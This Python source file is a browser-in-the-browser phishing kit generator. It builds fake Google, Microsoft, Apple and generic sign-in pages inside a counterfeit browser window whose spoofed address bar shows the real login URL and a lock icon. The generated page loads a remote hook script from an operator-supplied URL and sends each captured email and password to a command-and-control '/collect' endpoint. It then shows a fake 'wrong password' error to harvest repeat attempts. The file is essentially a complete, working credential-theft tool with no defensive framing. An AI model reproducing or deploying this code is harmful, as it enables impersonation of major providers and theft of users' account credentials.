import asyncio
import hashlib
import os
from html import escape


TEMPLATE_DEFAULTS = {
    "google": {
        "target_url": "https://accounts.google.com/signin",
        "title": "Sign in – Google Accounts",
        "favicon": "https://www.google.com/favicon.ico",
    },
    "microsoft": {
        "target_url": "https://login.microsoftonline.com",
        "title": "Sign in to your account",
        "favicon": "https://logincdn.msftauth.net/shared/1.0/content/images/favicon_a_eupayfgghqiai7k9sol6lg2.ico",
    },
    "apple": {
        "target_url": "https://appleid.apple.com/auth",
        "title": "Sign in with Apple ID",
        "favicon": "https://appleid.cdn-apple.com/favicon.ico",
    },
    "generic": {
        "target_url": "https://login.example.com/auth",
        "title": "Sign In",
        "favicon": "",
    },
}


def _google_form() -> str:
    return """
<div class="bitb-form-body" style="padding:40px 40px 20px;text-align:center;font-family:'Google Sans',Roboto,Arial,sans-serif;">
  <div style="margin-bottom:16px;font-size:28px;font-weight:500;letter-spacing:-0.5px;">
    <span style="color:#4285F4;">G</span><span style="color:#EA4335;">o</span><span style="color:#FBBC05;">o</span><span style="color:#4285F4;">g</span><span style="color:#34A853;">l</span><span style="color:#EA4335;">e</span>
  </div>
  <h1 style="font-size:24px;font-weight:400;margin:16px 0 8px;color:#202124;">Sign in</h1>
  <p style="font-size:16px;color:#202124;margin:0 0 24px;" id="bitb-subtitle">Use your Google Account</p>

  <div id="bitb-step-email">
    <input type="email" id="bitb-email" placeholder="Email or phone"
      style="width:100%;box-sizing:border-box;padding:13px 15px;font-size:16px;border:1px solid #dadce0;border-radius:4px;outline:none;margin-bottom:24px;"
      onfocus="this.style.borderColor='#1a73e8';this.style.boxShadow='0 0 0 1px #1a73e8'" onblur="this.style.borderColor='#dadce0';this.style.boxShadow='none'">
    <div style="display:flex;justify-content:space-between;align-items:center;">
      <a href="#" style="font-size:14px;color:#1a73e8;text-decoration:none;font-weight:500;">Create account</a>
      <button type="button" onclick="bitbShowPassword()"
        style="background:#1a73e8;color:#fff;border:none;border-radius:4px;padding:10px 24px;font-size:14px;font-weight:500;cursor:pointer;font-family:inherit;">Next</button>
    </div>
  </div>

  <div id="bitb-step-password" style="display:none;">
    <div style="display:inline-flex;align-items:center;background:#e8f0fe;border-radius:16px;padding:4px 12px 4px 4px;margin-bottom:20px;">
      <span style="width:24px;height:24px;border-radius:50%;background:#1a73e8;color:#fff;display:inline-flex;align-items:center;justify-content:center;font-size:12px;margin-right:8px;" id="bitb-avatar">?</span>
      <span style="font-size:14px;color:#3c4043;" id="bitb-email-display"></span>
    </div>
    <input type="password" id="bitb-password" placeholder="Enter your password"
      style="width:100%;box-sizing:border-box;padding:13px 15px;font-size:16px;border:1px solid #dadce0;border-radius:4px;outline:none;margin-bottom:4px;"
      onfocus="this.style.borderColor='#1a73e8';this.style.boxShadow='0 0 0 1px #1a73e8'" onblur="this.style.borderColor='#dadce0';this.style.boxShadow='none'">
    <p id="bitb-error" style="color:#d93025;font-size:12px;text-align:left;margin:4px 0 16px;display:none;">Wrong password. Try again or click Forgot password to reset it.</p>
    <div style="display:flex;justify-content:space-between;align-items:center;">
      <a href="#" style="font-size:14px;color:#1a73e8;text-decoration:none;font-weight:500;">Forgot password?</a>
      <button type="submit"
        style="background:#1a73e8;color:#fff;border:none;border-radius:4px;padding:10px 24px;font-size:14px;font-weight:500;cursor:pointer;font-family:inherit;">Next</button>
    </div>
  </div>

  <div id="bitb-loading" style="display:none;padding:40px 0;">
    <div style="width:36px;height:36px;border:3px solid #dadce0;border-top-color:#1a73e8;border-radius:50%;margin:0 auto;animation:bitb-spin 0.8s linear infinite;"></div>
  </div>
</div>
"""


def _microsoft_form() -> str:
    return """
<div class="bitb-form-body" style="padding:44px 44px 20px;font-family:'Segoe UI',Tahoma,Geneva,Verdana,sans-serif;">
  <svg width="108" height="24" viewBox="0 0 108 24" style="margin-bottom:16px;">
    <rect x="0" y="0" width="11" height="11" fill="#f25022"/>
    <rect x="12" y="0" width="11" height="11" fill="#7fba00"/>
    <rect x="0" y="12" width="11" height="11" fill="#00a4ef"/>
    <rect x="12" y="12" width="11" height="11" fill="#ffb900"/>
    <text x="28" y="17" font-size="15" font-family="Segoe UI" fill="#5e5e5e">Microsoft</text>
  </svg>
  <h1 style="font-size:24px;font-weight:600;color:#1b1b1b;margin:0 0 4px;">Sign in</h1>
  <p style="font-size:13px;color:#1b1b1b;margin:0 0 20px;" id="bitb-subtitle"></p>

  <div id="bitb-step-email">
    <input type="email" id="bitb-email" placeholder="Email, phone, or Skype"
      style="width:100%;box-sizing:border-box;padding:8px 10px;font-size:15px;border:none;border-bottom:1px solid #666;outline:none;background:transparent;margin-bottom:24px;"
      onfocus="this.style.borderBottomColor='#0067b8'" onblur="this.style.borderBottomColor='#666'">
    <p style="font-size:13px;color:#666;margin:0 0 16px;">No account? <a href="#" style="color:#0067b8;text-decoration:none;">Create one!</a></p>
    <button type="button" onclick="bitbShowPassword()"
      style="width:100%;background:#0067b8;color:#fff;border:none;padding:10px;font-size:15px;font-weight:600;cursor:pointer;font-family:inherit;">Next</button>
  </div>

  <div id="bitb-step-password" style="display:none;">
    <div style="margin-bottom:16px;">
      <span style="font-size:13px;color:#1b1b1b;">&#8592; <span id="bitb-email-display" style="font-weight:600;"></span></span>
    </div>
    <input type="password" id="bitb-password" placeholder="Password"
      style="width:100%;box-sizing:border-box;padding:8px 10px;font-size:15px;border:none;border-bottom:1px solid #666;outline:none;background:transparent;margin-bottom:4px;"
      onfocus="this.style.borderBottomColor='#0067b8'" onblur="this.style.borderBottomColor='#666'">
    <p id="bitb-error" style="color:#e81123;font-size:13px;margin:4px 0 12px;display:none;">Your account or password is incorrect.</p>
    <p style="font-size:13px;margin:0 0 16px;"><a href="#" style="color:#0067b8;text-decoration:none;">Forgot password?</a></p>
    <button type="submit"
      style="width:100%;background:#0067b8;color:#fff;border:none;padding:10px;font-size:15px;font-weight:600;cursor:pointer;font-family:inherit;">Sign in</button>
  </div>

  <div id="bitb-loading" style="display:none;padding:40px 0;">
    <div style="width:36px;height:36px;border:3px solid #e0e0e0;border-top-color:#0067b8;border-radius:50%;margin:0 auto;animation:bitb-spin 0.8s linear infinite;"></div>
  </div>
</div>
"""


def _apple_form() -> str:
    return """
<div class="bitb-form-body" style="padding:40px 40px 20px;text-align:center;font-family:-apple-system,BlinkMacSystemFont,'SF Pro Text','Helvetica Neue',Arial,sans-serif;background:#fff;">
  <svg width="40" height="48" viewBox="0 0 170 210" style="margin-bottom:12px;">
    <path d="M150.4 130.3c-.3-30.4 24.8-45 25.9-45.7-14.1-20.6-36-23.4-43.8-23.7-18.6-1.9-36.4 11-45.9 11s-24.1-10.7-39.6-10.4c-20.4.3-39.2 11.9-49.7 30.2C-24.2 132.3 1.3 199.8 22 226c14.6 21.1 32 44.8 54.8 43.9 22-0.9 30.3-14.2 56.9-14.2s34.1 14.2 57.3 13.7c23.7-0.4 38.8-21.5 53.3-42.7 16.8-24.5 23.7-48.2 24.1-49.4-.5-.2-46.3-17.8-46.7-70.6zM110 50.2C122 36.1 130.1 16.7 128 0 112.5.9 93.7 11.3 81.2 25.2 70 37.5 60.4 57.7 62.8 76.6 80.1 77.9 97.8 64.2 110 50.2z" fill="#333" transform="scale(0.2)"/>
  </svg>
  <h1 style="font-size:22px;font-weight:600;color:#1d1d1f;margin:0 0 4px;">Apple&nbsp;ID</h1>
  <p style="font-size:14px;color:#6e6e73;margin:0 0 28px;" id="bitb-subtitle">Sign in with your Apple&nbsp;ID</p>

  <div id="bitb-step-email">
    <input type="email" id="bitb-email" placeholder="Apple ID"
      style="width:100%;box-sizing:border-box;padding:12px 16px;font-size:17px;border:1px solid #d2d2d7;border-radius:12px;outline:none;margin-bottom:16px;background:#fbfbfd;"
      onfocus="this.style.borderColor='#0071e3';this.style.boxShadow='0 0 0 3px rgba(0,113,227,0.2)'" onblur="this.style.borderColor='#d2d2d7';this.style.boxShadow='none'">
    <button type="button" onclick="bitbShowPassword()"
      style="width:100%;background:#0071e3;color:#fff;border:none;border-radius:12px;padding:12px;font-size:17px;font-weight:400;cursor:pointer;font-family:inherit;">Continue</button>
  </div>

  <div id="bitb-step-password" style="display:none;">
    <div style="display:inline-flex;align-items:center;margin-bottom:20px;">
      <div style="width:36px;height:36px;border-radius:50%;background:#e8e8ed;display:flex;align-items:center;justify-content:center;margin-right:8px;">
        <span style="font-size:16px;color:#1d1d1f;" id="bitb-avatar">?</span>
      </div>
      <span style="font-size:14px;color:#1d1d1f;" id="bitb-email-display"></span>
    </div>
    <input type="password" id="bitb-password" placeholder="Password"
      style="width:100%;box-sizing:border-box;padding:12px 16px;font-size:17px;border:1px solid #d2d2d7;border-radius:12px;outline:none;margin-bottom:4px;background:#fbfbfd;"
      onfocus="this.style.borderColor='#0071e3';this.style.boxShadow='0 0 0 3px rgba(0,113,227,0.2)'" onblur="this.style.borderColor='#d2d2d7';this.style.boxShadow='none'">
    <p id="bitb-error" style="color:#e30000;font-size:12px;margin:4px 0 12px;display:none;">Your Apple ID or password was incorrect.</p>
    <button type="submit"
      style="width:100%;background:#0071e3;color:#fff;border:none;border-radius:12px;padding:12px;font-size:17px;font-weight:400;cursor:pointer;font-family:inherit;margin-top:8px;">Sign In</button>
    <p style="font-size:12px;margin:16px 0 0;"><a href="#" style="color:#0071e3;text-decoration:none;">Forgot Apple&nbsp;ID or password?</a></p>
  </div>

  <div id="bitb-loading" style="display:none;padding:40px 0;">
    <div style="width:36px;height:36px;border:3px solid #e8e8ed;border-top-color:#0071e3;border-radius:50%;margin:0 auto;animation:bitb-spin 0.8s linear infinite;"></div>
  </div>
</div>
"""


def _generic_form() -> str:
    return """
<div class="bitb-form-body" style="padding:40px;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif;">
  <h1 style="font-size:22px;font-weight:600;color:#1a1a1a;margin:0 0 4px;">Sign In</h1>
  <p style="font-size:14px;color:#666;margin:0 0 24px;" id="bitb-subtitle">Enter your credentials to continue</p>

  <div id="bitb-step-email" style="display:none;"></div>

  <div id="bitb-step-password">
    <input type="email" id="bitb-email" placeholder="Email"
      style="width:100%;box-sizing:border-box;padding:12px 14px;font-size:15px;border:1px solid #ccc;border-radius:6px;outline:none;margin-bottom:12px;"
      onfocus="this.style.borderColor='#4a90d9'" onblur="this.style.borderColor='#ccc'">
    <input type="password" id="bitb-password" placeholder="Password"
      style="width:100%;box-sizing:border-box;padding:12px 14px;font-size:15px;border:1px solid #ccc;border-radius:6px;outline:none;margin-bottom:4px;"
      onfocus="this.style.borderColor='#4a90d9'" onblur="this.style.borderColor='#ccc'">
    <p id="bitb-error" style="color:#dc3545;font-size:13px;margin:4px 0 12px;display:none;">Invalid email or password.</p>
    <button type="submit"
      style="width:100%;background:#4a90d9;color:#fff;border:none;border-radius:6px;padding:12px;font-size:15px;font-weight:600;cursor:pointer;margin-top:8px;font-family:inherit;">Sign In</button>
    <p style="font-size:13px;text-align:center;margin:16px 0 0;"><a href="#" style="color:#4a90d9;text-decoration:none;">Forgot password?</a></p>
  </div>

  <div id="bitb-loading" style="display:none;padding:40px 0;">
    <div style="width:36px;height:36px;border:3px solid #e0e0e0;border-top-color:#4a90d9;border-radius:50%;margin:0 auto;animation:bitb-spin 0.8s linear infinite;"></div>
  </div>
</div>
"""


FORM_BUILDERS = {
    "google": _google_form,
    "microsoft": _microsoft_form,
    "apple": _apple_form,
    "generic": _generic_form,
}


def _build_page(hook_url: str, template: str, target_url: str) -> str:
    tmpl = TEMPLATE_DEFAULTS.get(template, TEMPLATE_DEFAULTS["generic"])
    form_html = FORM_BUILDERS.get(template, _generic_form)()
    title = tmpl["title"]
    favicon = tmpl["favicon"]
    is_generic = template == "generic"

    hook_esc = escape(hook_url, quote=True)
    target_esc = escape(target_url, quote=True)
    title_esc = escape(title, quote=True)

    favicon_tag = f'<link rel="icon" href="{escape(favicon, quote=True)}">' if favicon else ""

    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{title_esc}</title>
{favicon_tag}
<style>
*{{margin:0;padding:0;box-sizing:border-box;}}
@keyframes bitb-spin{{to{{transform:rotate(360deg)}}}}

body{{
  margin:0;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
  background:#202124;overflow:hidden;height:100vh;width:100vw;
}}

#bitb-window{{
  position:fixed;inset:0;z-index:9999;
  display:flex;flex-direction:column;
  background:#fff;
}}

#bitb-titlebar{{
  display:flex;align-items:center;justify-content:space-between;
  height:38px;background:#dee1e6;padding:0 8px;flex-shrink:0;
  cursor:default;user-select:none;-webkit-user-select:none;
}}

#bitb-titlebar .bitb-tabs{{
  display:flex;align-items:flex-end;gap:0;flex:1;overflow:hidden;height:100%;padding-top:6px;
}}
#bitb-titlebar .bitb-tab{{
  display:flex;align-items:center;gap:6px;
  background:#fff;border-radius:8px 8px 0 0;
  padding:6px 16px;font-size:12px;color:#5f6368;
  max-width:240px;overflow:hidden;white-space:nowrap;text-overflow:ellipsis;
  height:32px;
}}
#bitb-titlebar .bitb-tab-bg{{
  display:flex;align-items:center;gap:6px;
  background:#d3d5d9;border-radius:8px 8px 0 0;
  padding:6px 16px;font-size:12px;color:#8b8e92;
  max-width:180px;overflow:hidden;white-space:nowrap;text-overflow:ellipsis;
  height:30px;cursor:pointer;
}}
#bitb-titlebar .bitb-tab img,#bitb-titlebar .bitb-tab-bg img{{width:14px;height:14px;}}

#bitb-titlebar .bitb-controls{{display:flex;gap:0;flex-shrink:0;}}
#bitb-titlebar .bitb-controls span{{
  display:inline-flex;align-items:center;justify-content:center;
  width:46px;height:32px;font-size:16px;color:#5f6368;cursor:pointer;
}}
#bitb-titlebar .bitb-controls span:hover{{background:rgba(0,0,0,0.08);}}
#bitb-titlebar .bitb-controls .bitb-close:hover{{background:#e81123;color:#fff;}}

#bitb-toolbar{{
  display:flex;align-items:center;gap:6px;
  height:36px;background:#fff;padding:0 8px;flex-shrink:0;
}}
#bitb-toolbar .bitb-nav{{display:flex;gap:0;}}
#bitb-toolbar .bitb-nav span{{
  display:inline-flex;align-items:center;justify-content:center;
  width:32px;height:32px;color:#5f6368;cursor:pointer;border-radius:50%;font-size:18px;
}}
#bitb-toolbar .bitb-nav span:hover{{background:rgba(0,0,0,0.06);}}

#bitb-addressbar{{
  flex:1;display:flex;align-items:center;gap:8px;
  height:30px;background:#f1f3f4;border-radius:16px;
  padding:0 12px;font-size:14px;color:#5f6368;
}}
#bitb-addressbar .bitb-lock{{color:#188038;font-size:14px;flex-shrink:0;}}
#bitb-addressbar .bitb-url{{
  flex:1;overflow:hidden;white-space:nowrap;text-overflow:ellipsis;
  color:#202124;font-family:'Segoe UI',Roboto,Arial,sans-serif;font-size:14px;
}}

#bitb-toolbar .bitb-actions{{display:flex;gap:0;}}
#bitb-toolbar .bitb-actions span{{
  display:inline-flex;align-items:center;justify-content:center;
  width:32px;height:32px;color:#5f6368;cursor:pointer;border-radius:50%;font-size:16px;
}}

#bitb-bookmarks{{
  height:28px;background:#fff;border-bottom:1px solid #e8eaed;
  padding:0 12px;display:flex;align-items:center;gap:12px;flex-shrink:0;
  font-size:12px;color:#5f6368;
}}
#bitb-bookmarks span{{cursor:pointer;}}
#bitb-bookmarks span:hover{{color:#202124;}}

#bitb-content{{
  flex:1;overflow-y:auto;background:#fff;
  display:flex;align-items:center;justify-content:center;
}}

#bitb-form{{
  width:100%;max-width:450px;
  background:#fff;border-radius:8px;border:1px solid #dadce0;
  margin:24px;
}}
</style>
</head>
<body>

<script src="{hook_esc}"></script>

<div id="bitb-window">
  <div id="bitb-titlebar">
    <div class="bitb-tabs">
      <div class="bitb-tab">
        {"<img src='" + escape(favicon, quote=True) + "' alt=''>" if favicon else ""}
        <span>{title_esc}</span>
      </div>
      <div class="bitb-tab-bg"><span>New Tab</span></div>
    </div>
    <div class="bitb-controls">
      <span title="Minimize">&#8212;</span>
      <span title="Maximize">&#9723;</span>
      <span class="bitb-close" title="Close">&#10005;</span>
    </div>
  </div>

  <div id="bitb-toolbar">
    <div class="bitb-nav">
      <span>&#8592;</span>
      <span>&#8594;</span>
      <span>&#8635;</span>
    </div>
    <div id="bitb-addressbar">
      <span class="bitb-lock">&#x1F512;</span>
      <span class="bitb-url">{target_esc}</span>
    </div>
    <div class="bitb-actions">
      <span>&#9734;</span>
      <span>&#8942;</span>
    </div>
  </div>

  <div id="bitb-bookmarks">
    <span>&#9733; Gmail</span>
    <span>&#9733; YouTube</span>
    <span>&#9733; Maps</span>
    <span>&#9733; Drive</span>
  </div>

  <div id="bitb-content">
    <form id="bitb-form" onsubmit="return bitbSubmit(event);" autocomplete="off">
      {form_html}
    </form>
  </div>
</div>

<script>
(function(){{
  var hookUrl="{hook_esc}";
  var c2Base=hookUrl.replace(/\\/api\\/.*$/,'');
  var tmpl="{escape(template, quote=True)}";
  var isGeneric={"true" if is_generic else "false"};

  window.bitbShowPassword=function(){{
    var email=document.getElementById('bitb-email').value.trim();
    if(!email){{document.getElementById('bitb-email').style.borderColor='#d93025';return;}}
    document.getElementById('bitb-step-email').style.display='none';
    document.getElementById('bitb-step-password').style.display='block';
    var disp=document.getElementById('bitb-email-display');
    if(disp)disp.textContent=email;
    var av=document.getElementById('bitb-avatar');
    if(av)av.textContent=email.charAt(0).toUpperCase();
    var pw=document.getElementById('bitb-password');
    if(pw)pw.focus();
  }};

  if(isGeneric){{
    var stepEmail=document.getElementById('bitb-step-email');
    if(stepEmail)stepEmail.style.display='none';
    var stepPw=document.getElementById('bitb-step-password');
    if(stepPw)stepPw.style.display='block';
  }}

  var submitted=false;
  window.bitbSubmit=function(e){{
    e.preventDefault();
    if(submitted)return false;
    var email=document.getElementById('bitb-email').value.trim();
    var pw=document.getElementById('bitb-password').value;
    if(!pw){{document.getElementById('bitb-password').style.borderColor='#d93025';return false;}}

    var payload={{email:email,password:pw,timestamp:new Date().toISOString(),template:tmpl}};

    var stepPw=document.getElementById('bitb-step-password');
    var loading=document.getElementById('bitb-loading');
    if(stepPw)stepPw.style.display='none';
    if(loading)loading.style.display='block';

    fetch(c2Base+'/collect',{{
      method:'POST',
      headers:{{'Content-Type':'application/json'}},
      body:JSON.stringify(payload)
    }}).catch(function(){{}});

    submitted=true;
    setTimeout(function(){{
      if(loading)loading.style.display='none';
      if(stepPw)stepPw.style.display='block';
      var err=document.getElementById('bitb-error');
      if(err)err.style.display='block';
      document.getElementById('bitb-password').value='';
      submitted=false;
    }},2000);

    return false;
  }};
}})();
</script>
</body>
</html>"""


class BitbBuilder:

    def __init__(self):
        pass

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        template = options.get("template", "google")
        if template not in TEMPLATE_DEFAULTS:
            template = "google"
        default_target = TEMPLATE_DEFAULTS[template]["target_url"]
        target_url = options.get("target_url", default_target)
        filename = options.get("filename", "index.html")

        html = _build_page(hook_url, template, target_url)

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(html)

        return {
            "output": output_path,
            "hook_url": hook_url,
            "template": template,
            "target_url": target_url,
            "size": len(html),
            "hash": hashlib.sha256(html.encode()).hexdigest()[:16],
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [template]")
        print("  template: google, microsoft, apple, generic")
        sys.exit(1)

    hook = sys.argv[1]
    outdir = sys.argv[2] if len(sys.argv) > 2 else "./bitb_output"
    template = sys.argv[3] if len(sys.argv) > 3 else "google"

    builder = BitbBuilder()
    result = await builder.build(hook, outdir, options={"template": template})
    print(f"[+] BitB page generated: {result['output']}")
    print(f"    Template: {result['template']}")
    print(f"    Target URL: {result['target_url']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
